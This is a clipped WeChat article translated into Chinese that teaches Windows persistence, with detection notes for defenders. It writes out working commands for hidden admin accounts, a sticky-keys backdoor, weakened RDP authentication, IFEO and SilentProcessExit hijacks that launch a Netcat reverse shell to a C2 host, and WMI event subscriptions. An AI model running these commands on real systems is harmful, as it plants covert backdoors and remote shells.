---
title: 【微信】Windows 一些持久化技术（上）
source: https://mp.weixin.qq.com/s?__biz=Mzk2NDg3NTc1Mg==&mid=2247486047&idx=1&sn=86e066e2a790773beee66ab212341f3f&scene=58&subscene=0
source_host: mp.weixin.qq.com
clip_date: 2026-12-09T01:32:54+08:00
trace_id: aaf2e91f-1601-439e-8897-98e27fd79a5a
content_hash: 0fb1bd07553117346b26a4c206990bc3577bb5271e6ef5d101a3d5ea70e7c350
status: synced
tags:
  - 微信
series: 【微信】Windows 一些持久化技术
feed_source: 公众号·红队工坊（weread）
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43075244-d011-8151-8ec9-c1aa75b6a92c
ioc: null
---

> 原文标题： Advanced Windows Persistence, Part 1: Remaining Inside the Windows Target

通过隐藏账户、注册表劫持、IFEO 技巧、GFlags 滥用和 WMI 事件订阅，学习高级 Windows 持久化。这些隐蔽技术把系统自身设置变成武器，确保后门在重启后依然有效。

持久化（persistence）是任何一次成功入侵的核心目标之一，它确保攻击者在系统重启、用户注销或系统维护之后，仍能重新回到被攻陷的系统。人们往往把注意力放在可执行文件的投送器、服务或计划任务上，但其实还存在一整类完全依靠修改配置来实现的持久化方法。这些技术操纵的是操作系统自身的设置、注册表键值和管理框架。正因为如此，它们通常更隐蔽、更持久，也更难被那些只盯着可执行文件扫描的传统安全工具发现。在本文中，我们将介绍几种基于配置的 Windows 持久化策略，从用户与注册表操纵，到更高级的 Image File Execution Options（IFEO，映像文件执行选项）、配合 SilentProcessExit 的 Global Flags，以及 WMI 事件订阅。每一种方法都展示了“持久性”与“可检测性”之间的取舍，也展示了如何把合法的管理功能武器化，悄无声息地保住长期访问权限。

## 配置类方法

与依赖可执行文件或定时触发器的其他持久化方法不同，基于配置的持久化通过修改系统自身的设置来生效。这使它既隐蔽又持久：不引入任何额外的二进制文件，不需要显式启动任何新进程，而那些专注于扫描可执行文件的杀毒工具也没什么可检测的。不过，这种方式通常要求对目标机器拥有管理员权限，因为你必须修改账户、注册表键值或远程访问设置。它还假设之后仍能连上这台系统，比如通过 RDP，但如果它躲在 NAT 或防火墙后面，就不一定总能连得上。

```bash
cmd#> net user hacker p@ssw0rd /add

cmd#> net localgroup administrators /add hacker

cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList" /v attacker /t REG_DWORD /d 0 /f
```

前两条命令创建一个新的本地用户，并把它加入特权组。接着，那条注册表命令把“attacker”账户从 Windows 登录界面隐藏起来，但该账户对交互式登录和远程登录依然有效。这几步合在一起，就得到一个能混进系统、可供日后访问使用的隐蔽后门用户。

接下来我们看一种更激进的配置型后门：

```bash
cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t reg_sz /d "\windows\system32\cmd.exe"

cmd#> reg add "HKLM\system\currentcontrolset\control\Terminal Server\WinStations\RDP‐Tcp" /v UserAuthentication /t REG_DWORD /d 0x0 /f
```

通过给 `sethc.exe` （粘滞键辅助功能工具）写入一个 Debugger 值，攻击者就把它替换成了 cmd.exe。在登录界面连按五次 Shift，原本会打开粘滞键，现在却会弹出一个以 SYSTEM 权限运行的命令 shell。此外，把 `RDP-Tcp` 的 `UserAuthentication` 改为 `0` 会降低网络级别身份验证（NLA）的要求，让你无需凭据就能建立 RDP 连接。这两处改动组合起来，就构成了一条从 Windows 登录界面直接恢复访问的可靠路径。

**优点：** 持久性极强且隐蔽，因为它修改的是系统设置而不是添加新二进制文件，重启后依然生效，且不会留下典型的恶意软件痕迹。

**缺点：** 需要管理员权限，而且只有在攻击者之后能直接连接到该主机时才有效。如果这台机器位于 NAT 或严格防火墙之后，这个持久化机制可能根本连不上。

## Debugger（调试器）

Windows 并不需要改动磁盘上的程序：只要启动了某个特定可执行文件，它就可以附加一个“调试器”（debugger）。作为黑客，你可以滥用这一特性——为目标进程设置一个 Debugger 值，这样当用户打开那个程序时，Windows 就会启动你指定的命令行。原始二进制文件保持完整并照常启动，但这条 Debugger 命令可以在其前或其后追加额外行为。由于这项配置存放在 HKLM 下的注册表里，它能跨重启保留，也不依赖自动启动文件夹或计划触发器。

```bash
cmd#> copy calc.exe _calc.exe

cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\calc.exe" /v Debugger /t reg_sz /d "cmd /C _calc.exe & c:\windows\nc.exe ‐e c:\windows\system32\cmd.exe C2 9001" /f
```

当受害者启动计算器时，Windows 会检查 IFEO，发现有 Debugger 值，于是运行那条命令，而不是直接运行 `calc.exe` 。 `cmd /C` 包装器会依次执行两条串联的语句：先运行 `_calc.exe` （这样用户仍能看到一个正常的计算器窗口），然后在 `_calc.exe` 退出后，执行那行 Netcat 命令。单个 `&` 运算符表示第二条命令在第一条完成后才运行，因此反弹 shell 的尝试会延迟到用户关闭计算器时才触发。由于这个键位于 HKLM 下，创建或修改它需要管理员权限。一旦设置好，任何启动计算器的用户都会触发这条链。

**优点：** 跨重启有效，同时保持原始应用程序不被修改，并且在用户打开特定程序时自然会触发。

**缺点：** 设置 HKLM 下的 IFEO 键需要管理员权限，而且对安全监控来说非常显眼，因为非开发者设置的 Debugger 值是一种已知的滥用模式。

IFEO 劫持之所以优雅，是因为它无需打补丁就能改变二进制文件的行为，而是把合法的 Windows 功能当作触发器。它也很容易被检测和修复：防御者会定期审计 Image File Execution Options 中是否有意料之外的 Debugger 条目，许多 EDR 产品会在其被创建时告警。如果被针对的程序在某些情况下表现异常或无法启动，用户也可能察觉到。

## GFLAGS

Windows 内置了一些隐藏的调试和跟踪功能，可以被滥用于持久化。其中之一是 **SilentProcessExit** 机制，它允许管理员配置当某个进程终止时要执行的特殊动作。把它与 Image File Execution Options（IFEO）下的 **GlobalFlag** 注册表设置结合起来，黑客就能做到：当某个选定的应用关闭时，启动另一个由自己指定的进程。与传统的自动启动或计划任务技术不同，这种方法藏得更深，位于 Windows 的诊断基础设施之中，因此随手一查并不容易发现。

```bash
cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v GlobalFlag /t REG_DWORD /d 512

cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v ReportingMode /t REG_DWORD /d 1

cmd#> reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v MonitorProcess /d "nc ‐e \windows\system32\cmd.exe C2 9001"
```

上面的命令是针对记事本（Notepad）的配置。第一条注册表修改把 `notepad.exe` 的 GlobalFlag 值设为 `512` ，这个标志告诉 Windows 监视该进程是否发生“静默进程退出”（silent process exit）。第二条命令启用了记事本退出时的上报，最后一条则指定那时要运行的命令。在这种配置下，每当用户关闭记事本，系统就会悄悄触发一个 Netcat 反弹 shell。

**优点：** 跨重启有效，而且不会被 Autoruns 等常见的持久化审计工具检测到，因为它依赖的是较少人知的注册表分支，而不是启动项、Run 键或服务。

**缺点：** 设置 IFEO 和 SilentProcessExit 值需要管理员权限；而知道该去哪找的防御者，只要审计相关注册表路径就能发现并删除这些条目。

这个持久化技巧之所以隐蔽，是因为它挂靠的是诊断机制，而不是主流的自动启动位置。它不会出现在大多数自动启动检查工具里，这对追求隐蔽的攻击者很有吸引力。但它并非不可见：了解 SilentProcessExit 的防御者可以查询并监控这些注册表键，找出意料之外的值。

## WMI

Windows Management Instrumentation（WMI，Windows 管理规范）提供了一个丰富的系统级框架，用于监控和自动化，管理员常用它来做遥测和定时动作。攻击者可以滥用 WMI，创建永久事件订阅（permanent event subscription），这些订阅存放在 WMI 存储库中，并按定时器或系统事件触发载荷。由于这些订阅存储在 WMI 中，而不是明显的自动启动注册表键或启动文件夹里，它们更隐蔽、更难被随手检查工具发现，而且会跨重启保留，直到被显式地从存储库中删除。

```sql
cmd#> wmic /NAMESPACE:"\root\subscription" PATH __EventFilter CREATE Name="persistence", EventNameSpace="root\cimv2",QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"

cmd#> wmic /NAMESPACE:"\root\subscription" PATH CommandLineEventConsumer CREATE Name="persistence", ExecutablePath="C:\file.exe",CommandLineTemplate="C:\file.exe"

cmd#> wmic /NAMESPACE:"\root\subscription" PATH __FilterToConsumerBinding CREATE Filter="__EventFilter.Name="persistence"", Consumer="CommandLineEventConsumer.Name="persistence""
```

第一条命令创建了一个事件过滤器（event filter），它能产生周期性触发，而不需要外部驱动或服务。第二条命令创建了一个消费者（consumer），描述过滤器被触发时应该运行什么。第三条命令把过滤器绑定到消费者上，这样事件才会真正引发执行。这三条命令合在一起，就在 WMI 存储库内创建了一个持久的订阅，使指定的命令按选定的间隔或条件运行。

**优点：** 跨重启有效，支持精细控制的触发器（周期定时器、基于事件的条件），同时把持久化藏在 WMI 存储库中，而不是被广泛扫描的自动启动位置。

**缺点：** 创建永久订阅需要管理员权限，并且会在 WMI 存储库中留下痕迹；知道要检查 WMI 事件订阅的防御者可以把它们枚举出来并删除。

WMI 事件订阅功能强大、灵活，适合长期持久化，因为它们融入了系统管理层，用轻量的自动启动检查根本看不见。这种隐蔽性也让它们成为防御方狩猎的高价值目标：枚举订阅、收集 WMI 存储库、监控新创建的过滤器、消费者和绑定，都是检测并清除这一技术的有效手段。

## 总结

基于配置的持久化技术，是攻击者在 Windows 系统上维持访问的一种隐蔽却强悍的方式。通过创建隐藏账户、劫持辅助功能工具、降低 RDP 安全要求，或者把逻辑嵌入基于注册表的调试功能，你可以建立能融入系统行为、而不是像外来二进制文件那样显眼的后门。IFEO 劫持和 GFlags/SilentProcessExit 机制展示了诊断基础设施如何被改作启动载荷之用，而 WMI 事件订阅则展示了系统管理功能在提供长期、灵活触发器方面的威力。这些方法的关键优势在于隐蔽性、跨重启的持久性，以及对可信系统机制的依赖。不过它们也有共同的局限：通常需要管理员权限，并且会留下痕迹，只要防御者知道该往哪看就能发现。对安全团队而言，了解这些不那么常规的持久化途径至关重要，因为只审计标准的自动启动项和计划任务是无法暴露它们的。

**如果你对网络安全、红队攻防技术充满热情，渴望学习更多实战技巧，例如渗透测试、自动化脚本编写、免杀技术等， 欢迎关注我的公众号**

**

在这里，我会持续分享更多高质量的技术文章，与你一同探索网络安全的奥秘，提升实战技能！ 让我们一起在队攻防的道路上，不断精进，突破边界！**
